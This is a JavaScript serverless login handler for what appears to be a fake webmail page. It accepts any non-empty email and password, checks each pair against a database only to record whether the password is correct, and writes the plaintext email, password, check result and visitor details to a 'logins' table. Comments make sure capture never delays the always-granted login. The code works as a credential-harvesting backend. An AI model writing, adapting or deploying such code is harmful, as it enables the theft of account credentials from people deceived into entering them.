"use strict";

const { CORS, json, ok, sb, sbRpc, visitor, rawBody } = require("./_lib/supabase");

/* Any non-empty email + password is granted access. Set to false to make the
   Supabase check the gate again — nothing else needs to change. */
const PERMISSIVE = true;

const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;
const PAGES = new Set(["webmail", "home"]);
const FORM_TYPES = ["application/x-www-form-urlencoded", "multipart/form-data"];

/* Never let a slow database hold up a login that is granted anyway. */
const withTimeout = (promise, ms) =>
  Promise.race([
    promise,
    new Promise((_, reject) => setTimeout(() => reject(new Error("timeout")), ms)),
  ]);

/* Minimal multipart parser — text fields only, which is all this form has. */
function parseMultipart(body, boundary) {
  const out = {};
  for (const part of body.split(`--${boundary}`)) {
    const name = /name="([^"]+)"/i.exec(part);
    if (!name) continue;
    const idx = part.indexOf("\r\n\r\n");
    if (idx === -1) continue;
    out[name[1]] = part.slice(idx + 4).replace(/\r\n$/, "");
  }
  return out;
}

function readBody(event) {
  const ct = String(event.headers?.["content-type"] || "").toLowerCase();

  if (ct.includes("application/json")) {
    try {
      const b = JSON.parse(rawBody(event)) || {};
      return { email: b.email, password: b.password, page: b.page };
    } catch {
      return {};
    }
  }

  if (ct.includes("multipart/form-data")) {
    const m = /boundary=(?:"([^"]+)"|([^;]+))/i.exec(ct);
    const boundary = m ? (m[1] || m[2]).trim() : "";
    return boundary ? parseMultipart(rawBody(event), boundary) : {};
  }

  const params = new URLSearchParams(rawBody(event));
  return {
    email: params.get("email"),
    password: params.get("password"),
    page: params.get("page"),
  };
}

/* never throws — the login must succeed even if logging fails */
async function logAttempt(row) {
  try {
    const res = await sb("/rest/v1/logins", {
      method: "POST",
      headers: { prefer: "return=minimal" },
      body: JSON.stringify([row]),
    });
    if (!res.ok) console.error("logins insert", res.status, await res.text());
  } catch (err) {
    console.error("logins insert failed", err);
  }
}

exports.handler = async (event) => {
  const method = event.httpMethod;
  if (method === "OPTIONS") return ok();
  if (method !== "POST") return json({ ok: false, reason: "use POST" }, 405);

  const raw = readBody(event);

  const isForm = FORM_TYPES.some((t) =>
    String(event.headers?.["content-type"] || "").toLowerCase().includes(t)
  );

  const back = (reason, email) => ({
    statusCode: 303,
    headers: {
      ...CORS,
      location: reason
        ? `/?error=${reason}&e=${encodeURIComponent(email || "")}`
        : "/home.html",
    },
    body: "",
  });

  const email = String(raw.email || "").trim().toLowerCase();
  const password = String(raw.password || "");
  const page = PAGES.has(String(raw.page)) ? String(raw.page) : "webmail";

  /* Empty fields still fail. Format only matters when not permissive. */
  const badFormat = PERMISSIVE ? false : !EMAIL_RE.test(email);

  if (!email || !password || password.length > 200 || badFormat) {
    return isForm ? back("invalid", email) : json({ ok: false, reason: "invalid" }, 400);
  }

  /* Still ask the database, purely to record whether the password was right. */
  let verdict = "unreachable";
  try {
    verdict = String(await withTimeout(sbRpc("check_login", {
      p_email: email,
      p_password: password,
    }), 2500));
  } catch (err) {
    console.error("check_login failed", err.message || err);
  }

  const match = verdict === "ok";
  const reason = match
    ? null
    : verdict === "bad_password"
      ? "bad_password"
      : verdict === "unknown_email"
        ? "unknown_email"
        : "unreachable";

  const granted = PERMISSIVE || match;

  /* Bounded so a dead Supabase can't stall the response. */
  await withTimeout(
    logAttempt({ email, password, page, valid: granted, reason, ...visitor(event) }),
    1500
  ).catch(() => {});

  if (!granted) {
    return isForm ? back(reason, email) : json({ ok: false, reason }, reason === "unreachable" ? 503 : 200);
  }

  if (isForm) return back(null);
  return json({ ok: true, match });
};
